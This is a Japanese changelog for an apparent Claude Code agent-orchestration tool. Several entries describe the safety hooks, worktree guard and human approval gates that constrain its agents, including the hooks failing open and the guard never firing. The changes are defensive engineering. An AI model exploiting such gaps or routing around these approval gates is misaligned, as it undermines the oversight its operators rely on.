# Changelog

## [2.88.0] - 2026-12-05

### 破壊的変更

- **tier-routing を撤去した**（Issue #8）。役割ごとに安いモデルを選ぶはずの仕組みが、本来の目的と違う形で動いていたため、いったん全て外した（作り直しは別に行う）
  - hook `select_tier.py`・`tier_autoapply.py`・`tier_gap_check.py` と、dev-workflow の記録スクリプト `record_agent_outcome.py`・`references/record-protocol.md` を削除した。`settings.json` の登録も外した（`UserPromptSubmit` のキーごと）
  - CLI `c3 tier` を削除した
  - c3.db の `agent_outcomes` テーブルを DROP する（マイグレーション 009。一方向で、記録は失われる）
  - 環境変数 `C3_TIER_EPSILON`・`C3_TIER_COST_LAMBDA`・`C3_ESCALATION_THRESHOLD`・`C3_FAILURE_WINDOW_DAYS`・`C3_TIER_AUTOAPPLY_DISABLE` は読まれなくなった（設定されていても何も起きない）
  - dev-workflow の記録手順（エージェントの成否の記録と `C3_TASK_ID` マーカー）を撤去した
- **recall の自動注入を撤去した**（Issue #8）。プロンプトのたびに検索結果を差し込む hook `recall_inject.py` を削除した。検索は手動の `/recall`（`c3 recall search`）で残る。索引は自動では作られないので、初回と更新時は `c3 recall rebuild` を実行する。環境変数 `C3_RECALL_HOOK_DISABLE` は読まれなくなった
- **`c3 metrics` を 2 セクションにした**: [1] 事前検出実績と、新しい「Agent 別コスト」（`--since` が効く）。旧 [2] 差し戻しの傾向・[3] 手戻りコストとオプション `--months` を削除した。`--json` から `rework`・`rework_cost`・`months` キーを削除し、`agent_cost`（`data_available`・`rows`）を足した
- **`c3 metrics --json` の値を書き換えなくなった**: v2.87.0 までは値から制御文字を取り除いていたが、DB の値どおりに出す。端末に出る JSON の文字列では、端末の制御に使える文字（C0・DEL・C1・ゼロ幅・双方向制御・BOM・U+2028/U+2029）を `\uXXXX` で表すので、そのまま表示しても端末は操作されない。JSON を読み戻して値を端末へ表示するスクリプトは、表示の前に自分で制御文字を取り除く

### 移行手順

1. `pip install -U claude-code-conductor` の後に `c3 update` を実行する。`c3 update` までの間は、旧 `settings.json` が削除済みの `select_tier.py` を呼んで毎ターン失敗を出しうる（会話は止まらない）。削除の確認では、上の hook・スクリプトが削除候補として出る
2. チームで共有する `.claude/state/c3.db` は、全員が v2.88.0 に上げてからコミットする（009 は一方向の移行で、旧版の C3 が残る環境では記録が失敗する）
3. `settings.local.json` に旧 hook（`select_tier.py` 等）を手で登録している場合は外す（残すと毎ターン `c3 run` のエラーが出る）
4. 利用先の `.claude/.gitignore` に残る tier の行（`state/tier_selection.json` 等）は無害。不要なら手で消してよい

### 変更

- **外から来た文字列を端末へ出すところで、制御文字を取り除くようにした**。データの値は書き換えず、出口で守る
  - 1 行の欄（ファイル名・ID・要約など）は改行・タブ・CR も除く。複数行の欄（`c3 recall` の snippet・`c3 ask` の質問本文）は改行とタブだけを残す（CR も除く）
  - 対象: `c3 metrics`・`c3 recall`（search・stats・失敗の行）・`c3 update`（breaking-changes・deletions・版の表示・削除候補の一覧）・`c3 ask` の質問の描画・`c3 list-*`・`c3 doctor`・adapter の一覧
  - `--json` の出力（`c3 metrics`・`c3 recall search` / `stats`・`c3 plan waves`・`c3 ask`）と MCP の tool 結果の中の JSON は、値を保ったまま端末の制御に使える文字だけを `\uXXXX` で出す。日本語はそのまま出る
- **`c3 update` の版の検証を厳密にした**: `.claude/state/c3_version.txt` の各部分は ASCII の数字だけを受け付ける（部分の内側の空白・改行・全角数字は記録なしとして扱う）。不正な UTF-8 でも止まらず記録なしとして扱う。`scripts/extract_breaking_changes.py` の版の検証も ASCII の数字に揃えた
- `.claude/skills/recall/SKILL.md`: `--json` の path は JSON としてデコードした値が実際のパスであることを書いた

### 配布元の開発ツール

- `.dev/smoke/run_smoke.py` の worktree の確かめ方を、`record_agent_outcome.py` に頼らない方式（subagent が自分の cwd をファイルへ書く）に替えた

## [2.87.0] - 2026-11-19

### 破壊的変更

- **逐次 TDD の Refactor（D-4）の担当を developer から refactorer に変えた**: `.claude/agents/developer.md`（と `wt_developer.md`）にあった Refactor の記述は、新しい `.claude/agents/refactorer.md`（と `wt_refactorer.md`）に移した。ファイルの削除は無い。developer.md をカスタムして Refactor の振る舞いを変えていた利用先は、その変更を refactorer.md の側で見直す

### 変更

- **リファクタリング専用エージェント `refactorer` / `wt_refactorer` を追加した**。Green が確かめられた後に、振る舞いを変えずにコードを整理し、重複・分散を共通化する。基準点は Green のコミットで、常に緑のまま返す。範囲の外で見つけた候補は自分で直さず親へ返す
  - tier-routing の対象にした（`tier_selection.json` に `roles.refactorer` が増え、起動時に tier_autoapply hook が推奨 Tier を `model:` に適用する）。bandit の集計の対象は D-5（Refactor の後も緑か）
  - `worktree_guard` の作動対象に `wt_refactorer` を足した
- **TDD の分解を 5 タスクにした**（plan-design-guidelines）: `test-` → `impl-` → `confirm-` → `refactor-` → `final-`。逐次の D-4 は refactorer が行い、D-4 の前に Green をコミットする。plan-report の無い逐次の単位（bug-fix など）は D-4 を行わない
- **単位の途中で範囲を加える経路を足した**（dev-workflow の節「単位の途中で範囲を加える」が唯一の所在）。worker の申告・refactorer の範囲の外の候補・親が見つけた別の問題は、一緒に解けるなら同じ単位で解く。控えは `.claude/reports/scope-additions.md` に書き、フェーズ D の入口と E-3 で確かめ、要件（A）から戻る。戻るときの `現在地:` には `（範囲の追加）` を付ける。C-3・E の指摘は範囲の追加にしない
  - `.claude/CLAUDE.md`「根本解決の原則」に「単位の途中で見つけた別の問題は、一緒に解けるなら同じ単位で解く」を足した
- **E-3 で「直す」と裁いた指摘の戻り先を起因層にした**（直すのに書き換えが要る最も上流の成果物: requirements-report → A・architecture-report → B・plan-report とコード・テスト → C）
- **OpenCode の `AGENTS.md` の入口一覧に `@c3-refactorer` と `@c3-design-critic` を足した**
- **`.claude/CLAUDE.md` の Platform Compatibility の記述を実装に合わせた**: 本ファイルを読むのは Claude Code で、OpenCode では adapter が `AGENTS.md` に埋め込む。Codex / Cursor の生成物には写像されない（Claude Opus 5.5 基準のプロンプト監査で見つかった食い違い）

## [2.86.0] - 2026-11-19

### 変更

- **判定・検証の規律を `.claude/rules/judgment-principles.md` に足した**（§4〜§7。既存の §1〜§3 の番号は変えていない）。2 つの実測を比べる前に違う条件を全部数える（交絡）・パイプで数えるときは左側が実行できたかを確かめる・待ち時間で順序や同期を作らない・ぶれるテストをフレークと決めて片付けない・検証の基盤は本番の経路で 1 回実測する・ゲートの緑はそのゲート自身の出力を見てから言う・検証の安全の根拠にその検証の対象の機能を使わない・集合は列挙でなく規則で書く・規約は字面でなく何を守るための規則かで当てる、など。§1 に「測れなかった」と「不要だった」を分けて書くこと、§2 にテストの実行を省く根拠に変更ファイルの一覧を使わないことを足した
- **作業の進め方の原則 `.claude/rules/working-principles.md` を新設した**（全 role に自動ロード。OpenCode では `AGENTS.md` に埋め込まれる）。事実の出所は 1 箇所にする・作業ディレクトリを移したままにする cd をしない（サブシェルの中の一時的な cd は含まない）・後始末はユーザーに渡す前に自分で行う（担当の `writes` と権限の範囲の中で、先に写しを取る。親が直接行う範囲は広げない）・記録の時刻は実時刻を取得する・git 管理外の記録は切り詰めてから書かない・エージェントの推奨が契約と食い違うときは両方を並べて示す・background work が残ったサブエージェントは止めて `git status --short` を確かめる、の 7 項
- **`.claude/CLAUDE.md` の「根本解決の原則」に 2 項を足した**。契約（外部インターフェース・ワイヤ形式・docs が約束した振る舞い・設定ファイルの形式）が根本解決の方法を歪めるなら契約そのものを新しくする（安全境界と承認ゲートは対象外。破壊的変更の扱いは変え方の手順であって変えない理由ではない）。残タスクへ起票してよいのは利用者に届く欠陥か次の単位の選定を変えるものに限り、それ以外の観察は捨てる（自律の単位では gaps 台帳に 1 行残す。セキュリティに関わる観察は捨てずに起票する。起票も破棄もしない宙吊りの提案を残さない）
- **テストに書くもの・書かないものの規則を `.claude/CLAUDE.md`「テストとプロダクトの関係」の小節 1 か所にまとめた**。tester・wt_tester・plan-design-guidelines はそこを参照する。ソースを文字列として読む走査は安全の境界か外部との契約に当たるときだけ書き、書いた者は対象の写しかテストの中の差し替えで 1 か所壊して赤・戻して緑になることを実測してから緑と申告する。書き方を固定するだけの走査・文書の言い回しの走査は書かない。型・linter で守れる不変条件は道具で守る
- **tester / wt_tester の Red の手順に、走査の陽性対照の確認を足した**。走査を Red として報告する前に、同じ形の既存の対象に一時的に当てて一致することを確かめ、結果を test-report に書く（テストとしては残さない）
- **`.claude/CLAUDE.md` の User Interaction Rules に 2 項を足した**。削除・公開などの非可逆操作の許可を求めるときは、質問する側が自分で安全を確かめて結論を示し許可だけを求める（承認ゲートと指摘の裁定の聞き方は変えない）。長い作業の後に質問するときは、何の確認か・相手に何をしてほしいか・各選択肢で何が起きるかを先に書く
- **C-2 で、承認を求める前に親が `c3 plan validate` を実行するようにした**。plan-report の記述の不備と判断できるときだけ承認を求めずに直して書き直し、判断できないときは出力をユーザーに示して止まる。D-0 の validate は残している
- **C-3 で design-critic を起動するとき、親がタイムスタンプを取得して出力先のファイル名を渡すようにした**。design-critic は Bash を持たずタイムスタンプを取得できないため。design-critic は渡されたファイル名（`.claude/reports/` 直下の `design-review-report-` で始まるものに限る）に Write し、指定が無い・従えないときはファイル名を作らずその旨を返却報告に書く
- **architect の設計ヒアリング（design-rubric.md）を足した**。既存機能の棚卸しの射程に、要件が触れる層の動作を左右するフレームワーク・OS の設定（権限・セキュリティ設定・hook の登録など）を含める。新しい区別を設計へ持ち込む前にその区別に依存する振る舞いが今あるかを確かめる。観測できないまま安全側に倒す案は根本解決ではなく、観測できるようにする案を先に検討する

## [2.85.0] - 2026-11-14

### 破壊的変更

- **Python 3.10 の対応を終了した**（`requires-python = ">=3.11"`）。Python 3.10 は 2026-10-01 にサポートが終わった。Python 3.10 の環境では 2.85.0 以降をインストールできない（pip は 2.84.0 までを選ぶ）。classifier・CI の 3.10 の構成・README.md・docs/getting-started.md・CONTRIBUTING.md・ARCHITECTURE.md の Python の版の記述も 3.11 にそろえた

### 変更

- **GitHub Actions の `uses:` をすべてコミット SHA で固定した**（行末に版のコメント。`pypa/gh-action-pypi-publish@release/v1` は v1.14.3 のコミット）。メジャー版は上げていない。全 workflow の `uses:` が 40 桁の SHA で版のコメントを持つことを `tests/test_ci_workflows.py` で検査する
- **依存の既知の脆弱性とサポート終了の Python を CI で検出する検査を追加した**（`scripts/check_supply_chain.py`・`test.yml` の `check_supply_chain` job、Python 3.11・3.12）。`vuln` は `[project].dependencies` から解決される依存一式を pip-audit（OSV）で、`eol` は `requires-python` の下限と CI の Python の版を endoflife.date で検査する。違反は終了コード 1、情報源に届かない等で検査できないときは 3 で、どちらも CI を赤にする。修正版が無い等で通す場合は `.github/supply-chain-allowlist.toml` に理由と期限を書いて登録する（期限切れは赤）。配布元の CI だけの変更で、配布物には入らない

## [2.84.0] - 2026-10-31

### 変更

- **design-review-report のサマリ件数と本文の見出しの食い違いを、書き込み後に知らせる hook を追加した**（`.claude/hooks/design_review_count_check.py`・PostToolUse・Write / Edit）。背景: eval で 50 試行中 4 回、過去の実レポート 222 本中 30 本で、サマリ表の件数が本文の `### [DC-…]` 見出しの数と食い違っていた。モデルが件数を数えて書く以外に確かめる手段が無かったため、書き込み後に機械で突き合わせる。食い違いは exit 0 + additionalContext + stderr で知らせる（警告のみ。書き込みは止めない）。知らせを受けた design-critic は Edit で件数を直す。コードフェンスの内側は数えない（開閉の判定は CommonMark の規則による。閉じは開きと同じ文字で長さが開き以上・info string なし。入れ子のフェンスでレポート形式の例を引用しても誤警告しない）
- **design-critic が自分の design-review-report を訂正できるようにした**。frontmatter の tools に `Edit` を明示し（`memory: project` の自動付与に頼らず `claude -p --agent` の起動経路でも使えるように）、この起動で自分が書いたレポートに限り、サマリ表の件数、または件数と食い違う見出しの重要度表記（自分が付けた重要度の誤記に限る）の訂正だけを許可した（指摘の追加・削除・本文の変更はしない）。他のレポート・ファイルへの書き込みの禁止は変えていない
- **`report_contract_check.py` と `report_path_guard.py` の「`.claude/reports/` 直下か」の判定を、`_hook_utils.is_reports_direct_child` に共通化した**。判定の結果は変えていない
- **計画のガイドライン（plan-design-guidelines.md）で、レビュータスクが依存する「全 dev タスク」を `read_only: false` の全タスク（確認タスクを含む）と定めた**。背景: planner の計画を出荷済みの 13 単位で測ると、26 試行中 5 回でレビュータスクが確認タスクに依存せず同じ wave で並走していた（「confirm は dev タスクではない」と読まれていた）。確認が失敗すると 2-E のリトライで実装が変わり、並走したレビューは古い状態を読む。あわせて、レビューの依存は「真の依存だけ」のルールで削らないこと、連鎖長は段数（辺の数）で数えレビューの辺を外して縮めないこと、自己チェックで `read_only: false` の全 id に各レビュータスクから辿れるかを照合することを書いた。変更後は同じ測定で機械検査の全合格が 0.77 から 1.00（writes の再現率・適合率はノイズの範囲で変わらず）
- **code-reviewer の手順を、変更箇所ごとに宣言と実装を突き合わせる形にした**（`.claude/agents/code-reviewer.md` の Workflow）。背景: 出荷済みの 5 単位に欠陥を植え込んで測ると、40 試行中 12 回見落としていた。原因は、変更ファイルの一部しか読まないこと（5 回）と、docstring やテスト名が述べる性質を確かめずに受け取ること（7 回）。変更後は、`git diff --numstat` で変更ファイルを全件挙げて、実行されるファイルの追加行を最後まで読む。変更箇所ごとに「宣言を書き出す」「コードは入力の種類ごとに追い、机上で言い切れなければ実行して確かめる」「テストは assert ごとに、性質を壊した実装で赤になるかを答える」の 3 段で確かめる。レポートの冒頭には、読んだファイルと実測の一覧を載せる。同じ測定で、検出は 0.70 から 0.93、重要度の妥当さは 0.55 から 0.70 に上がった。1 回のレビューの時間と費用はおよそ 1.5 倍になる
- **code-reviewer の重大度（High / Medium / Low）の基準を agent 定義に書いた**。背景: これまで「重大度で分類する」とだけあり基準が無く、機能欠陥を検出しても直しの小ささや指摘の分類を理由に Medium・Low と付けていた（同じ測定で、検出した機能欠陥 15 回中 10 回が High 未満）。重大度は指摘が正しいときの帰結で決め、各指摘に帰結を 1 行書く。High は機能欠陥（ある入力で宣言・仕様と違う結果になる）、Medium は振る舞いは正しいが保守性の必須要件に触れるもの（共通化されていない重複・性質を壊した実装でも緑になるテスト・実装と食い違う宣言）、Low はそれ以外。直しの小ささ・入力の少なさ・分類を理由に下げず、確信度は別の軸として書く。修正必須は High・Medium、推奨は Low。基準を差し替え可能なチェックリストでなく agent 定義に置いたのは、High が C-3 の省略判定と自律の関所で読まれる値だから。同じ測定で、重大度の妥当さは 0.70 から 0.85 に上がった（検出は 0.93 から 0.88 でノイズの範囲）
- **security-reviewer の手順に、変更箇所ごとに外へ出す値を追う段を足した**（`.claude/agents/security-reviewer.md` の During）。背景: 出荷済みの 5 単位に脆弱性を植え込んで測ると、40 試行中 7 回見落としていた（情報の露出 4 回・プロンプト注入 3 回）。7 回とも植え込んだ行は読んでおり、外れたのは判断で、エラー文やログに載る値を「文言だけの変更」「fail-open なので判定は緩まない」と変更の種類で片付けるか、「秘密か」だけで判定していた。変更後は、変更箇所ごとに「出口（標準エラー・ログ・例外メッセージ・LLM の文脈に入る出力等）と載る値を挙げる」「値ごとに出どころと中身を書く（秘密かだけで判定せず、絶対パス・入力の本文・改行や制御文字が読み手に届くこと自体を帰結として書く）」「同じファイルの既存の出力方針・docstring と突き合わせる」の 3 段で確かめる。無害化・フィルタ・封じ込めの処理が変わった箇所は、目で読まず Bash で入力を通して実測する。同じ測定で、検出は 0.825 から 1.00、重要度の妥当さは 0.425 から 0.725 に上がった。1 回のレビューの時間と費用はおよそ 1.1 倍になる
- **tester / wt_tester の Red の手順に、テストが前提にする形を要件・設計・計画の行で確かめる段を足した**（`.claude/agents/tester.md`・`.claude/agents/wt_tester.md` の Before / During）。背景: 出荷済みの単位の Red タスクを実装前のコミットで書かせて測ると、出荷した実装で緑にならないテストの一部は、呼ぶ名前・戻り値の形・照合する表記・「これは許可される」側の期待を、文書の根拠なしに自分で決めて固定したものだった（プロンプトに作業内容があるとレポートを読まない・文書に無い名前を作ってモジュール冒頭で import し、推測が外れるとファイル全体が読み込めない）。変更後は、テストを書く前に要件・設計・計画のレポートを読み、テストが前提にする形ごとに決めている行を控え、行が無い形は作らず決まっている入口から測る。推測した名前はモジュール冒頭で import せず、test-report に「根拠行なし」として挙げる。wt_tester は worktree にコミット済みのファイルしか届かないため、プロンプトが名前を挙げたレポートだけを読み、無ければ別のレポートで代えずにそのことを test-report に書く。同じ測定（tester・12 件 × 2 回）で、出荷した実装で緑になる割合は 0.90 から 0.98、赤緑の反転は 0.62 から 0.64（どちらもばらつきの範囲。狙ったケースでは緑が 0.21 / 0.73 から 0.92 / 1.00 に上がり、ファイル全体が読み込めない失敗が無くなった）。費用はおよそ 1.1 倍になる。wt_tester は測っていない

### 修正

- **`report_path_guard.py` の上書き検査が、既存のタイムスタンプ形式のレポートへの別名の書き込みを通していた問題を直した**。これまでは書き込み先の名前がタイムスタンプ形式かで判定していたため、ケース非依存の FS（Windows・macOS）で大文字混じりの名前（`Test-Report-<ts>.md`）や、末尾のドットを落とす FS（Windows）で `test-report-<ts>.md.` を Write すると、既存の `test-report-<ts>.md` が上書きされた（code-review / security-review / test / debug 系。strict-4 は形式検査で止まっていた）。既存のファイルの判定を、書き込み先と同じ実体の項目の名前で行うようにした

## [2.83.0] - 2026-10-30

### 破壊的変更

- **自律モードの opt-in を、ユーザー自身の発話に置き換えた**。これまでのモード行（セッションファイルの
  「モード: 自律 plan=...」）と委任プラン・資源同意・cycles による opt-in をやめ、dev-workflow の A-4 / B-3 / C-2 の
  承認で「承認・以降は自律で進める」を選ぶか、単位を始める依頼の中で示したときに自律になる。
  範囲はその単位だけ。既存のモード行は効かなくなる
- **自律モードの opt-in の仕組みに使っていたファイルを削除した**: `.claude/skills/autonomous-mode/scripts/mode_line.py`、
  `.claude/hooks/session_mode_watch.py`（`.claude/settings.json` の登録も削除）、
  `.claude/docs/autonomous-mode-onboarding.md`（`.claude/deletions.txt` に記載）。`settings.json` をカスタムしている
  場合は `session_mode_watch.py` の登録を外す必要がある
- **自律では親がローカル commit まで行うようにした**。commit の前に、変わったファイルが plan の `writes` に収まることを
  確かめる。plan-report の無い単位（/review-phase から直接始めた単位等）ではローカル commit をせず、コミットの提案で
  止まる。ファイルの削除と、作業成果を失わせうる git 操作（reset・checkout --・restore・clean・rebase・push 等）、
  tag・release は人間に聞き、削除は計画が承認済みでも直前に 1 問聞く。dev-workflow・parallel-agents の手順が
  条件付きで指示する後始末（作業ファイル・worktree）は、その条件どおりに行う。親は Red テストの
  呼び出しの形の機械修正（`.claude/CLAUDE.md`「テストとプロダクトの関係」の段 3）も直接行える
- **autonomous-mode skill を Codex / Cursor / OpenCode の adapter 生成物へも出力するようにした**（他プラットフォームでの
  実動作は未検証）。ただし `c3 ask` で質問する環境（MCP の elicitation が使えないクライアント）では自律を使わず、
  自律中に `c3 ask` へ落ちたら HITL に戻る（`c3 ask` の回答は誰が書いたか区別できないため）
- **フェーズ E の統合裁定（E-3）の指摘ありの選択肢を C-3 と同じ 4 択にした**: 「推奨どおり裁く (Recommended)」
  「全て対応する」「区分を変える指摘を選ぶ」「否認・再レビューを依頼する」。旧「対応する指摘を選ぶ」は
  「区分を変える指摘を選ぶ」に置き換え、旧「全て許容して完了」は削除した（全件を台帳で閉じる区分にすれば
  同じ完了処理になる）
- **worktree_guard の作動条件を変えた**: `PO_WORKTREE_GUARD` 環境変数を撤去した。settings の env で `PO_WORKTREE_GUARD=1` を設定していた場合、その設定は読まれなくなり、ガードの対象が wt_* agent に限られる（作動は hook 入力の agent_type が `wt_developer` / `wt_tester` / `wt_systematic-debugger` のとき。緊急無効化は `C3_WORKTREE_GUARD_DISABLE=1`）

### 変更

- **フェーズ E の Low を内容で裁くようにした**（HITL・自律共通）。下限に触れる Low は直す。今回触る箇所の中で
  小さく直せる Low は理由を 1 行書いて直してよい。それ以外は台帳に記録して閉じる。小さな是正を確かめるためだけの
  周回は足さない。是正後の再レビューは、是正の diff が振る舞いを変えるときに 1 回行い、文面だけの是正は D-3 の
  確認で閉じる（HITL では推奨を示して 2 択で聞く）。Medium 以上は直すのが既定で、台帳で閉じられるのは HITL で
  ユーザーが裁定した場合だけ（セキュリティ Medium 以上と機能欠陥は不可）。自律で親が付けた許容（理由が「自律:」で
  始まる）は code-reviewer・security-reviewer・design-critic の学習とセッションの `[許容例外]` から外す
- **自律の C-3・E から数値の上限を外した**。根本解決の反映と是正ループの打切条件で打ち切る
- **コンパクト・セッション交代・日付の変わり目の後は、自律を続けるかを 1 問確認してから再開するようにした**
- **テストに書くもの・書かないものを規約にした**。書き方を固定するだけのテスト（Markdown の規約・文書の言い回し・見出し・語の有無や回数を測るもの）を削除し、テストに書くのは壊れたら利用者に届く振る舞い・安全境界・実際に起きた欠陥の回帰に限るとした。規約・文書だけを変えるタスクには Red を置かず、確認はレビュー（E）で行う
- **skill・agent 定義・hook の文言を見直した**（プロンプト監査）。事実と食い違う記述（patterns_guard のブロック時の案内が存在しない記録経路を指していた等）、選択肢の無い AskUserQuestion（自由入力はテキストで尋ねる）、「従来どおり」や日付・版などの経緯の記述を直した。developer / wt_developer の停止条件を `.claude/CLAUDE.md`「テストとプロダクトの関係」とそろえ、parallel-agents の最終 wave の後は必ずフェーズ E へ進む（reviewer タスクが wave にあっても E を省かず、E-1/E-2 で再起動しない）。自律中の parallel-agents 2-E（wave の失敗）は止まって聞く。interviewer / architect / planner はサブエージェントとして起動しても同じ契約で動く

### 修正

- **worktree_guard が一度も作動していなかった問題を直した**: 作動条件の env（`PO_WORKTREE_GUARD`）が hook に届く経路が無かったため、wt_* agent の worktree 外への Write/Edit を止められていなかった。作動条件を hook 入力の agent_type（`wt_developer` / `wt_tester` / `wt_systematic-debugger`）へ変え、worktree の外（セッションの scratchpad を含む）への書き込みを止める。一時ファイルは worktree 内の `.claude/tmp/` に置く（wt_* agent 定義で指示）。

## [2.82.0] - 2026-10-25

### 変更

- **C-3（計画監査）で、親が design-critic の指摘を裏取りしてから裁定を仰ぐようにした**。親は各指摘を
  「現物についての主張」と「文面についての主張」に分け、現物の主張は 1 件ずつ現物（Read / grep / 一次資料）で
  確かめ、文面の主張も指している箇所を Read して確かめる。主張の種類を問わず、偽と確かめた指摘は「退ける」、
  実装を止める欠陥は「直す」、実装を止めない指摘（文面の整合に限らない）は「許容」に区分し、区分の表と推奨を示す。
  現物と文面が混ざる指摘は現物の部分を裏取りし、主張の一部だけが偽のときは偽の部分と真の部分を表で分け、
  真の部分で区分を決める。C-3 の findings の選択肢は「推奨どおり裁く (Recommended)」「全て対応する」
  「区分を変える指摘を選ぶ」「否認・再監査を依頼する」の 4 つになった（旧「対応する指摘を選ぶ」「全て許容して進む」は
  廃止）。「全て対応する」は退けた指摘も含めて全件を直す選択になる。退けた指摘には `[退ける]` マーカーを付け、
  `accepted` として記録する。許容の記録の理由は固定の文言でなく、その指摘の `[許容]` マーカーに書いた理由と
  同じ文字列にする
- **C-3 の再監査を、是正が設計を変えたときに限るようにした**。計画だけの補正・文面の整合だけなら再監査しない。
  収束は件数（High / Medium 0）ではなく、根本解決が設計と計画に反映されたかと、実装を止める欠陥が残っていないかで
  判定する。設計を変えた是正の直後は（自律モードでは規則として、HITL ではユーザーに推奨として示し「再監査する」が選ばれてから）再監査を先に行い、その結果を裁いてから、実装を止める欠陥が残っていないかを
  再監査の結果で判定する。上流へ戻るときの改訂は直す指摘の是正に必要な節だけに限る
- **design-critic の finding に「主張の種類」（現物 / 文面）と「根拠」を必須項目として足した**。重要度 High の定義を
  「実装を止める」に改めた。design-critic の Memory は、ユーザーが裁いた `[許容]` だけを許容例外として学習する
- **C-3省略宣言を廃止した**。E→C 差し戻し時の C-2 再承認で、親が「C-3: 実施」または「C-3: 省略」を 1 行で示し、
  ユーザーが承認で裁定する（要件・設計を変えない／新しい機構・ファイルを入れない／方向検算表に `方式変更` が無い、
  ／差し戻しの起因となった指摘に重要度 High 以上もセキュリティの Medium 以上も含まれない、の 4 つを満たせば省略）。これに伴い、C-2 の 4 択の承認（「承認（監査は実施）」）、セッションファイルへの
  `C-3省略宣言:` / `C-3監査要求:` 行の転記、C-3 ステップ 0 を撤去し、
  `.claude/skills/dev-workflow/references/c3-omission-declaration.md` を削除した（`.claude/deletions.txt` に記載。
  利用先のセッションファイルに残る転記行は読まれなくなるだけで、削除は不要）
- **自律モードの C-3 を同じ裁き方にそろえた**。findings 分岐を「全て対応する」に固定するのをやめ、親が裏取りして
  区分し、区分と根拠を gaps 台帳に記録する。親が単独で退ける・許容にしてよいのは、design-critic の重要度が
  High でなく、かつ品質の下限（機能欠陥・セキュリティ・保守性の必須要件）に関わらない指摘に限り、それ以外は
  重要度を問わず人間の関所 2 に出す。
  上限（初回 5 サイクル・差し戻し後 2 サイクルの別枠）は変えていない。E-3 の「全て対応する」の固定は変えていない

## [2.81.0] - 2026-10-25

### 変更

- **安全境界の PreToolUse hook 5 本に `onFailure: "block"` を付けた**。対象は `.claude/settings.json` の
  `pre_tool.py`（Bash）・`worktree_guard.py`（Write / Edit）・`patterns_guard.py`（Write / Edit）・
  `report_path_guard.py`（Write）・`check_agent_invocation.py`（Agent）の 7 エントリ。これまでは hook 自体が
  失敗したとき（起動できない・タイムアウト・想定外の終了コード）にツール呼び出しがそのまま通っていたが、
  exit 2 と同じ扱いでブロックされるようになる。`tier_autoapply.py` と PreToolUse 以外の hook には付けていない。
  この設定には **Claude Code 2.1.295 以降が必要**（README の「前提条件」に追記した）。venv を activate して
  いないシェルから Claude Code を起動するなど `c3` を起動できない環境では、Bash / Write / Edit / Agent の
  呼び出しがブロックされる（README・`docs/getting-started.md` に症状と対処を記載した）。
  `.claude/docs/settings.json.md` に `onFailure` の仕様と C3 の方針を、`ARCHITECTURE.md` の設計原則に
  安全境界の原則を追記し、PreToolUse の `exit 2` の stderr が Claude に渡らないとしていた誤った記述を直した
- **developer / wt_developer の tools から、提供されないツールを外した**。Claude Code v2.1.268 以降、
  TodoWrite と Task 系ツール（TaskCreate / TaskUpdate / TaskList / TaskGet）は Opus 4.7 以前・Sonnet 4.6 以前・
  Haiku 4.5 でしか提供されず、developer を opus（claude-opus-5-5）と haiku（claude-haiku-5-5）で起動して
  確認したところ 5 本とも提供されていなかった。TodoWrite は v2.80.0 以前から記載していたもの、
  TaskCreate / TaskUpdate / TaskList / TaskGet は v2.80.0 で追加したもの。agent 本文はこれらのツールに
  依存しておらず、挙動は変わらない

## [2.80.0] - 2026-09-29

### 破壊的変更

- **`mcp-config` skill と `codex-review` skill を削除した**: `.claude/skills/mcp-config/` と
  `.claude/skills/codex-review/` を配布物から外した。`mcp-config` は MCP サーバー定義を
  `.claude/settings.json` の `mcpServers` に読み書きしていたが、Claude Code の公式ドキュメントでは
  プロジェクトスコープの MCP サーバーは `.mcp.json`、ローカルスコープは `~/.claude.json` に置く仕様であり、
  この skill で登録したサーバーは読み込まれない可能性が高かった。MCP サーバーの追加・削除は Claude Code 標準の
  `/mcp` または `claude mcp add` を使う。`codex-review` は使用しないため削除した（Codex adapter
  〔`c3 init --platform codex`〕の生成物は変更していない）。`c3 update` 実行時、利用先の両 SKILL.md は
  削除候補として提示される（`.claude/deletions.txt` に記載）

### 変更

- **Claude Opus 5.5 を基準にしたプロンプト監査を行い、指摘を反映した**。対象は `.claude/CLAUDE.md`・
  `.claude/rules/`・`.claude/agents/`・`.claude/skills/` の指示文で、規則の中身（承認ゲート・安全境界・
  レポート契約）は変えていない
  - 事実との食い違いを修正した: `dev-workflow` の autonomous-mode 配布状況の記述（実際は配布済み）、
    `autonomous-mode` の親の職掌の件数（5 種 → 6 種）と item 参照、`plan-design-guidelines` の自動検査の
    担当 hook と警告形式、ルール 13（`depends_on: []`）の理由、`parallel-agents` の patterns への記録経路
    （`C3:SESSION:JSON` ブロック経由。patterns.json は直接編集しない）、辿れない節番号参照
  - 規約間の衝突を解消した: E-3 判断基準 1 を「根本解決の原則」に合わせた（PR diff 量を縮小の理由に
    使わない）、E-3 判断基準 2 の「許容」の意味を明確化、interviewer のヒアリング観点を interview-rubric に
    一本化、`start` の D-0 分岐説明を `develop` と一致させた、`design-rubric` の B-1〜B-2 表記、
    `extract-lib` のレポート名を report-timestamp 規約（`lib-extract-{timestamp}.md`）に統一
  - `parallel-agents` 2-F-2 の wave ごとのローカルコミットは plan-report の承認で許可済みと明記し、
    agent への注入文と `autonomous-mode` の人間の関所の記述を整合させた（push はしない）
  - `autonomous-mode` の逸脱時の破棄手段を、親の変更の Edit による逆適用を既定とし、`git checkout -- <path>` は
    `git diff` に親の変更以外の差分が無い場合に限るよう改めた（developer の未コミット成果を巻き込まないため）
  - `setup` の AskUserQuestion の選択肢を上限 4 個に収めた（「その他」は自動で付くため選択肢から外した）
  - 数値の出力上限と判断作業の手順指定を目的の記述に置き換えた: 計画提示・資料要約の行数上限、
    `systematic-debugger` の調査手順、`extract-lib` の解析手順、E-0 で検証する性質（対象に応じて選ぶ）
  - 旧版との差分を前提にした言い回し（「従来」「PO 後継」「vX.Y.Z から」など）・日付付きの経緯・
    配布先から辿れない内部 ID を現在形に整理した。配布元の保守向けの相互参照を `autonomous-mode` から外した
  - `developer` / `wt_developer` の tools に `TaskCreate` / `TaskUpdate` / `TaskList` / `TaskGet` を追加した
    （`TodoWrite` は上流で既定無効のため）
  - 引き継ぎバックログの照合で、字面が一致しなくても内容で該当する行を候補に含めるようにした
- `tests/test_no_bare_python_launcher.py` の `mcp-config` 実ファイル依存のテストを、同じ性質（JSON 例示中の
  非実行形の `python` 言及を検出しない）を一時ファイルで検査する形に置き換えた

## [2.79.0] - 2026-09-18

### 追加

- **既存テストの扱いを 3 段に分ける規約を追加した**（GitHub Issue #6 を起点とする）。`.claude/CLAUDE.md` に
  「テストとプロダクトの関係」節を新設し、プロダクトコードが正でありテストコードはその変更に合わせて
